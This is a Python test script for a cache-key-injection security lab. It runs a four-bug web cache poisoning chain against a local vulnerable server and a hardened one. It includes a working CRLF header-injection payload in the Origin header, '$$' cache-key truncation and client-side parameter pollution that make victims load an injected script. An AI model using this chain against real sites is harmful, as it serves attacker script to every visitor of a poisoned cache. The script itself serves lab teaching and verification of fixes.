#!/usr/bin/env python3
"""
Verification for the "Cache key injection" lab.

Proves the full four-bug chain against the vulnerable build and proves that the
hardened build blocks every step of it.

Run:  py tests/verify_cache_key_injection.py
Exit: 0 = all checks passed, 1 = something failed.
"""

import http.client
import os
import re
import sys
import urllib.parse

VULN_PORT = int(os.environ.get("VULN_PORT", "6900"))
SECURE_PORT = int(os.environ.get("SECURE_PORT", "6901"))
HOST = os.environ.get("LAB_HOST", "127.0.0.1")

PASS, FAIL = 0, 0


def check(name, cond, detail=""):
    global PASS, FAIL
    if cond:
        PASS += 1
        print("  [OK]   %s" % name)
    else:
        FAIL += 1
        print("  [FAIL] %s %s" % (name, ("-- " + detail) if detail else ""))


# --------------------------------------------------------------------------- #
# raw HTTP client (http.client keeps duplicate headers, which we need)
# --------------------------------------------------------------------------- #
class Resp:
    def __init__(self, status, headers, body):
        self.status = status
        self.headers = headers          # list of (name, value)
        self.body = body

    def get(self, name):
        for k, v in self.headers:
            if k.lower() == name.lower():
                return v
        return None

    def get_all(self, name):
        return [v for k, v in self.headers if k.lower() == name.lower()]

    def header_block(self):
        return "\r\n".join("%s: %s" % (k, v) for k, v in self.headers)


def request(port, path, headers=None, method="GET"):
    """Send one request. `path` is sent verbatim, so %0d%0a etc. stay literal."""
    conn = http.client.HTTPConnection(HOST, port, timeout=10)
    try:
        conn.putrequest(method, path, skip_host=False, skip_accept_encoding=True)
        for k, v in (headers or {}).items():
            conn.putheader(k, v)
        conn.endheaders()
        r = conn.getresponse()
        body = r.read()
        return Resp(r.status, list(r.getheaders()), body)
    finally:
        conn.close()


def cache_key(port, path, origin=None):
    """Ask the server what key it used (Pragma: x-get-cache-key)."""
    h = {"Pragma": "x-get-cache-key"}
    if origin is not None:
        h["Origin"] = origin
    r = request(port, path, h)
    raw = r.get("X-Cache-Key") or ""
    return raw.split("   [effective key:")[0].strip()


def effective_key(port, path, origin=None):
    """The key the server actually used.

    The vulnerable build appends a `[effective key: '...']` debug suffix; the
    hardened build returns the key verbatim (so we just strip the Origin part).
    """
    h = {"Pragma": "x-get-cache-key"}
    if origin is not None:
        h["Origin"] = origin
    r = request(port, path, h)
    raw = r.get("X-Cache-Key") or ""
    m = re.search(r"\[effective key: '(.*)'\]", raw)
    if m:
        return m.group(1)
    if not raw.strip():
        return None
    return raw.split("$$Origin=", 1)[0].strip()


# --------------------------------------------------------------------------- #
# a very small browser
# --------------------------------------------------------------------------- #
def browser_follow(port, path, max_hops=5):
    """GET `path`, following 302s. Returns the final Resp (and the hop list)."""
    hops = [path]
    for _ in range(max_hops):
        r = request(port, path)
        loc = r.get("Location")
        if r.status in (301, 302, 303, 307, 308) and loc:
            path = loc
            hops.append(path)
            continue
        return r, hops
    return r, hops


def browser_load_script(page_html, base_path):
    """Resolve <script src=...> the way a browser would (fragment dropped)."""
    m = re.search(r"<script src='([^']+)'", page_html)
    if not m:
        return None, None
    src = m.group(1)
    split = urllib.parse.urlsplit(src)
    # A browser never sends the fragment.
    request_path = split.path + (("?" + split.query) if split.query else "")
    return src, request_path


# --------------------------------------------------------------------------- #
# tests
# --------------------------------------------------------------------------- #
def test_bug1_utm_unkeyed(port, label):
    print("\n[%s] bug 1 - utm_content is stripped from the cache key" % label)
    a = effective_key(port, "/login?lang=en")
    b = effective_key(port, "/login?lang=en?utm_content=abc")
    check("key(/login?lang=en) is exposed", a is not None, str(a))
    check("key(/login?lang=en?utm_content=abc) is exposed", b is not None, str(b))
    if label == "vulnerable":
        check("utm_content does NOT change the key", a == b, "%r vs %r" % (a, b))
        # The unkeyed second '?' still injects real parameters.
        c = effective_key(port, "/login?lang=en?utm_content=z&cors=1&x=1")
        check("unkeyed '?' still appends &cors=1&x=1 to the key",
              c is not None and "cors=1" in c and "x=1" in c, str(c))
    else:
        check("utm_content DOES change the key (no stripping)", a != b,
              "%r vs %r" % (a, b))


def test_bug2_key_injection(port, label):
    print("\n[%s] bug 1b - '$$' truncates the effective cache key" % label)
    plain = effective_key(port, "/js/localize.js?lang=en&cors=1&x=1")
    injected = effective_key(port, "/js/localize.js?lang=en&cors=1&x=1$$zz")
    check("plain key exposed", plain is not None, str(plain))
    check("'$$' key exposed", injected is not None, str(injected))
    if label == "vulnerable":
        check("'$$' suffix collides with the plain key", plain == injected,
              "%r vs %r" % (plain, injected))
    else:
        check("'$$' does NOT collide (key kept verbatim)", plain != injected,
              "%r vs %r" % (plain, injected))


def test_bug3_header_injection(port, label):
    print("\n[%s] bug 3 - CRLF injection through the decoded Origin header" % label)
    payload = "x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)"
    r = request(port, "/js/localize.js?lang=en&cors=1&cb=hdr", {"Origin": payload})
    check("status 200", r.status == 200, str(r.status))
    if label == "vulnerable":
        check("injected Content-Length reached the wire",
              len(r.get_all("Content-Length")) >= 1 and "8" in r.get_all("Content-Length"),
              str(r.get_all("Content-Length")))
        check("injected body is served", b"alert(1)" in r.body, repr(r.body[:80]))
        check("reflected origin prefix survives", r.get("Access-Control-Allow-Origin") == "x",
              str(r.get("Access-Control-Allow-Origin")))
    else:
        check("no CRLF in any header value",
              all("\r" not in v and "\n" not in v for _k, v in r.headers))
        check("no injected body", b"alert(1)" not in r.body, repr(r.body[:80]))
        check("Vary: origin present", (r.get("Vary") or "").lower() == "origin",
              str(r.get("Vary")))


def test_bug4_cspp(port, label):
    print("\n[%s] bug 2 - client-side parameter pollution in the login page" % label)
    lang = "en&cors=1&x=1$$zz#"
    r = request(port, "/login/?lang=" + urllib.parse.quote(lang, safe=""))
    html = r.body.decode("latin-1")
    check("login page is 200", r.status == 200, str(r.status))
    m = re.search(r"<script src='([^']+)'", html)
    check("localize.js import present", m is not None)
    src = m.group(1) if m else ""
    if label == "vulnerable":
        check("lang is NOT url-encoded in the src",
              "lang=en&cors=1&x=1$$zz#" in src, src)
        check("CSPP controls a second cors parameter", src.count("cors=") == 2, src)
        check("attacker fragment terminates the src", "#" in src, src)
    else:
        check("lang IS url-encoded in the src", "%26" in src and "%23" in src, src)
        check("only one cors parameter survives", src.count("cors=") == 1, src)


def test_full_chain(port, label):
    print("\n[%s] FULL CHAIN - poison both entries, then be the victim" % label)
    request(port, "/reset")

    # ---- step a: poison the localize.js entry ----------------------------
    poison_origin = "x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)"
    r = request(port, "/js/localize.js?lang=en&cors=1&x=1$$zz", {"Origin": poison_origin})
    check("a) poison request returns 200", r.status == 200, str(r.status))
    if label == "vulnerable":
        check("a) poison response carries alert(1)", b"alert(1)" in r.body,
              repr(r.body[:60]))
    else:
        check("a) poison response is still the real script",
              b"document.cookie" in r.body and b"alert(1)" not in r.body,
              repr(r.body[:60]))

    # ---- step b: poison the home page ------------------------------------
    lang_cookie = "en%26cors=1%26x=1%24%24zz%23"
    r = request(port, "/?utm_content=zz", {"Cookie": "lang=" + lang_cookie})
    check("b) home poison returns 302", r.status == 302, str(r.status))
    loc = r.get("Location") or ""
    check("b) Location carries the CSPP payload", "cors" in loc, loc)

    # ---- step c: be the victim -------------------------------------------
    page, hops = browser_follow(port, "/")
    check("c) victim's first hop is a redirect", len(hops) >= 2, str(hops))
    check("c) victim lands on a login page (200)", page.status == 200, str(page.status))
    html = page.body.decode("latin-1")

    src, script_path = browser_load_script(html, hops[-1])
    check("c) login page imports localize.js", src is not None, html[:200])

    if label == "vulnerable":
        check("c) the import carries the attacker's parameters",
              src is not None and "$$zz#" in src, str(src))
        check("c) browser address drops the fragment",
              script_path is not None and "#" not in script_path, str(script_path))

        # The browser now fetches the script. This is the payoff.
        script = request(port, script_path)
        check("c) script request hits the poisoned entry",
              (script.get("X-Cache") or "").lower() == "hit", str(script.get("X-Cache")))
        check("c) POISONED SCRIPT BODY IS SERVED", b"alert(1)" in script.body,
              repr(script.body[:80]))
        check("c) real script body is gone",
              b"document.cookie" not in script.body, repr(script.body[:80]))

        # And an innocent second victim gets the very same poisoned script.
        second, _ = browser_follow(port, "/")
        src2, path2 = browser_load_script(second.body.decode("latin-1"), "/login/")
        script2 = request(port, path2)
        check("c) second victim is poisoned too", b"alert(1)" in script2.body,
              repr(script2.body[:80]))
    else:
        check("c) no attacker parameters in the import",
              src is None or "$$" not in src, str(src))
        script = request(port, script_path) if script_path else None
        check("c) script body is the real one",
              script is not None and b"document.cookie" in script.body,
              repr(script.body[:80]) if script else "n/a")
        check("c) no alert(1) anywhere on the victim path",
              script is not None and b"alert(1)" not in script.body)


def test_secure_key_untouched(port):
    print("\n[secure] extra - the hardened key keeps every byte")
    k = effective_key(port, "/js/localize.js?lang=en&cors=1&x=1$$zz")
    check("key contains '$$zz' verbatim", k is not None and "$$zz" in k, str(k))
    k2 = effective_key(port, "/login?lang=en?utm_content=abc")
    check("key contains 'utm_content'", k2 is not None and "utm_content" in k2, str(k2))


def main():
    print("=" * 68)
    print("Lab: Cache key injection - verification")
    print("vulnerable : http://%s:%d" % (HOST, VULN_PORT))
    print("hardened   : http://%s:%d" % (HOST, SECURE_PORT))
    print("=" * 68)

    # ---- vulnerable build ------------------------------------------------
    request(VULN_PORT, "/reset")
    test_bug1_utm_unkeyed(VULN_PORT, "vulnerable")
    test_bug2_key_injection(VULN_PORT, "vulnerable")
    test_bug3_header_injection(VULN_PORT, "vulnerable")
    test_bug4_cspp(VULN_PORT, "vulnerable")
    test_full_chain(VULN_PORT, "vulnerable")

    # ---- hardened build --------------------------------------------------
    test_bug1_utm_unkeyed(SECURE_PORT, "secure")
    test_bug2_key_injection(SECURE_PORT, "secure")
    test_bug3_header_injection(SECURE_PORT, "secure")
    test_bug4_cspp(SECURE_PORT, "secure")
    test_full_chain(SECURE_PORT, "secure")
    test_secure_key_untouched(SECURE_PORT)

    print("\n" + "=" * 68)
    print("%d passed, %d failed" % (PASS, FAIL))
    if FAIL == 0:
        print("RESULT: SOLVED")
        return 0
    print("RESULT: FAILED")
    return 1


if __name__ == "__main__":
    sys.exit(main())
